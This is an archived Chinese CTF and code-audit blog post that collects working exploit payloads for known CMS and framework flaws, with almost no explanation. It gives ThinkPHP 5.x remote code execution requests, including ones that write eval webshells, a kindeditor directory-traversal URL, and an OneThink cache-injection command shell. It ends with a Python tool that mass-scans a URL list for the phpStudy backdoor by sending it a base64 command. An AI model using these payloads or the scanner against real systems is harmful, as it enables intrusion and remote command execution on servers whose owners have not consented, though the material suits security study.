---
title: 遇到过的cms和框架的漏洞
author: ctf
blog_name: 书鱼
blog_url: https://ctf.org.cn/
source_url: https://ctf.org.cn/2019/12/04/%E4%B9%8B%E5%89%8D%E7%9A%84/%E9%81%87%E5%88%B0%E8%BF%87%E7%9A%84cms%E5%92%8C%E6%A1%86%E6%9E%B6%E7%9A%84%E6%BC%8F%E6%B4%9E
published_at: '2019-12-04'
archived_at: '2027-01-02'
category: 05-code-audit
tags: []
summary: '远程执行命令payload(不唯一): 写文件payload(不唯一): 记得urldecode 然后访问'
license: 版权归原作者所有
content_hash: sha256:4d703ea6c87a367c823be04fd4940faf57a93a6aa1b8b612d03bf7109d1cf37f
---

> **原文标题**：遇到过的cms和框架的漏洞
> **作者 / 博客**：ctf（[书鱼](https://ctf.org.cn/)）
> **原文链接**：<https://ctf.org.cn/2019/12/04/%E4%B9%8B%E5%89%8D%E7%9A%84/%E9%81%87%E5%88%B0%E8%BF%87%E7%9A%84cms%E5%92%8C%E6%A1%86%E6%9E%B6%E7%9A%84%E6%BC%8F%E6%B4%9E>
> **发布日期**：2019-12-04 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### ThinkPHP 5.0.x、5.1.x、5.2.x 全版本REC(远程命令/代码执行漏洞)

```
index.php?s=captcha
post:
_method=__construct&filter=system&method=get&server[REQUEST_METHOD]=whoami
```

远程执行命令payload(不唯一):

```
index.php?s=index/think\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=whoami
```

写文件payload(不唯一):

```
index.php?s=/index/think\app/invokefunction&function=call_user_func_array&vars[0]=file_put_contents&vars[1][]=shell1.php&vars[1][]=<?phpinfo();?>i
```

```php
php5可以利用assert去rce，php7就需要用session文件包含比较稳妥。 _method=__construct&method=get&filter[]=assert&get[]=var_dump(file_put_contents('.o.php',base64_decode(shell)));

session: _method=__construct&filter[]=think\Session::set&method=get&get[]=adPD9waHAgQGV2YWwoJF9HRVRbJ3InXSk7Oz8%2bab&server[]=1
_method=__construct&filter[]=strrev&filter[]=think__include_file&method=get&server[]=1&get[]=php://filter/convert.base64-encode/resource=/tmp/sess_2333`
```

### kindeditor编辑器的文件目录遍历漏洞

```
http://2c0bc5a13a96421a844a8ec8ec3743efc0c7f53181614fcc.changame.ichunqiu.com/kindeditor/php/file_manager_json.php?path=../
```

### OneThink CMS的缓存漏洞

```
新建用户
%0a$a=$_GET[a];#%0asystem($a);#
```

记得urldecode
然后访问

```
http://19640660af614d60879d5f56b41efc7ae9b0ab83ffb74fd0.changame.ichunqiu.com/Runtime/Temp/2bb202459c30a1628513f40ab22fa01a.php?a=ls
```

### phpstudy后门检测

```python
# !/usr/bin/env python
# -*- coding:utf-8 -*-

import gevent
from gevent import monkey

gevent.monkey.patch_all()
import requests as rq

def file_read(file_name="http-200-list.txt"):
    with open(file_name, "r") as f:
        return [i.replace("\n", "") for i in f.readlines()]

def check(url):
    '''
    if "http://" or "https://" not in url:
        url = "https://" + url
    '''
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/77.0.3865.90 Safari/537.36 Edg/77.0.235.27',
        'Sec-Fetch-Mode': 'navigate',
        'Sec-Fetch-User': '?1',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3',
        'Sec-Fetch-Site': 'none',
        'Accept-Charset': 'ZWNobyBlZVN6eHU5Mm5JREFiOw==',  # 输出 eeSzxu92nIDAb
        'Accept-Encoding': 'gzip,deflate',
        'Accept-Language': 'zh-CN,zh;q=0.9',
    }
    try:
        res = rq.get(url, headers=headers, timeout=3)
        if res.status_code == 200:
            res.text.find('eeSzxu92nIDAb')
            #print(res.text.find('eeSzxu92nIDAb'))
            if res.text.find('eeSzxu92nIDAb')>-1:
                print("[存在漏洞] " + url)
                f=open("ok.txt","a")
                f.write("[存在漏洞] " + url+"\n")
                f.close()
            else:
            	print("[不存在漏洞] " + url)
    except Exception as e:
        #raise e
        print("[超时] " + url)
if __name__ == '__main__':
    print("phpStudy 批量检测 (需要 gevent,requests 库)")
    print("使用之前，请将URL保存为 url.txt 放置此程序同目录下")
    input("任意按键开始执行..")
    tasks = [gevent.spawn(check, url) for url in file_read()]
    print("正在执行...请等候")
    gevent.joinall(tasks)
    wait = input("执行完毕 任意键退出...")
```
